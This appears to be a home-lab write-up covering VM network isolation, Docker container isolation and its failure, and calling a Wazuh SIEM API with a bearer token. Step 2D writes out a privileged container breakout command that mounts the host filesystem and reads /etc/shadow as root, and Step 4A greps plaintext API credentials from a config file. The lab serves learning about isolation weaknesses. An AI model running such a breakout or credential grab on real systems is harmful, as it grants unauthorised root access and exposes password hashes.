Goals: view how VMs and containers are kept separate, how that can fail, and how to call security tool's API safely.

# Step 1: virtualization and VM isolation

## A. Confirming which network each VM is plugged into
* Kali is only on lab-atk
* Ubu-Srv is only on lab-lan
* FW-01 is on all of them

<img width="940" height="525" alt="image" src="https://github.com/user-attachments/assets/5746395a-fcb8-465a-991b-f369a5c1d4d7" />

## B. Is my desktop reachable from the lab networks?
No.
<img width="771" height="193" alt="image" src="https://github.com/user-attachments/assets/25f4aec7-2071-46e8-8ec4-63ccfcc67eb6" />



## C. Anything shared between my desktop and the VM's
Yes, it does currently show my USB pass through. Something to fix at some point, but not worried about that at the moment.  
<img width="1183" height="277" alt="image" src="https://github.com/user-attachments/assets/fcbd6f84-8afc-42ae-a1ae-72591b1edb5b" />

## D. What is the VM from the desktops point of view? Here we are checking to see the qemu process for each VM. We don't want root to be listed here anywhere in the event that if someone breaks out of the VM
it would contain limited access on my host device.
<img width="1183" height="227" alt="image" src="https://github.com/user-attachments/assets/2f57d36a-b8a9-48b4-b8aa-94071d326833" />

# Step 2: containers, and how their isolation fails

## A. Starting a web server in a container.

```bash
sudo docker exec web ps
ps -eo pid,user,cmd | grep '[n]ginx'
sudo docker exec web uname -r
uname -r
```


## B. Compare the view inside the docker & outside.


```bash
sudo docker exec web ps
ps -eo pid,user,cmd | grep '[n]ginx'
sudo docker exec web uname -r
uname -r
```

<img width="1405" height="549" alt="image" src="https://github.com/user-attachments/assets/b0b9fe40-ea84-4c49-a5b4-a544f2fb66a5" />

## C. Checking it's limit & Settings
```bash
sudo docker stats --no-stream web
sudo docker inspect -f '{{.HostConfig.Privileged}}' web
sudo docker history nginx:alpine
```
First we can see it shows the 128Mib memory limit. 
<img width="2215" height="151" alt="image" src="https://github.com/user-attachments/assets/89ac63cc-91c6-4413-aa0f-3b605fb2e71e" />

Now checking the privileged accessed confirms false.
<img width="1683" height="82" alt="image" src="https://github.com/user-attachments/assets/d25fbf4d-a5e5-4d3c-9617-38361e844447" />

This simply displays the docker history specifically for nginx:alpine.
<img width="2434" height="1039" alt="image" src="https://github.com/user-attachments/assets/ba1f35b3-06f4-4683-aef5-2cd4e0e817bf" />

## D. Breaking the isolation on purpose.

Removes most restrictions, mounts the server's whole disk inside the container & making that disk root folder. 
```bash
sudo docker run --rm --privileged -v /:/host alpine chroot /host sh -c 'id; cat /etc/hostname; wc -l /etc/shadow'
```
We can see now that this shows uid=0(root), Ubu-Srv, and /etc/shadow meaning the container read the server's password file as root.
<img width="874" height="189" alt="image" src="https://github.com/user-attachments/assets/bad648f9-0448-42ee-ab47-64dd703f19dc" />

## E. Viewing who else can do this, and cleaning it up.
```bash
getent group docker
sudo docker rm -f web
```
So this shows Docker, which should mean anyone in the docker group can perform the previous activity in D without sudo access.
<img width="874" height="189" alt="image" src="https://github.com/user-attachments/assets/a5b790fe-3ebf-4072-8921-cd91e2df1fa2" />

# Step 4: calling a security API

## A. Find the API password, on SIEM-01
```bash
sudo grep -A 6 '^hosts' /usr/share/wazuh-dashboard/data/wazuh/config/wazuh.yml
```
This displays the file the dashboard uses to log into the API and contains the password and username in plaintext.

## B. Try without logging in.
Here are are attempting to login without any API key and it returned error 401, refused. 
```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://10.10.10.10:55000/agents
```

## C. Log in and get a token
We login with the user name, and then enter the password identified in A, where it grants us a valid token. 
```bash
TOKEN=$(curl -sk -u wazuh-wui -X POST 'https://10.10.10.10:55000/security/user/authenticate?raw=true')
echo "$TOKEN" | cut -c1-3
```

## D. Use the token
Login attempt again this time using the token where it works and lists the machines with access to it. 
```bash
curl -sk -H "Authorization: Bearer $TOKEN" 'https://10.10.10.10:55000/agents?select=id,name,ip,status&pretty=true'
```

## E. Look inside the token, then clear it
Essentially decoding the token to see more details about it. 
```bash
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null; echo
unset TOKEN
```
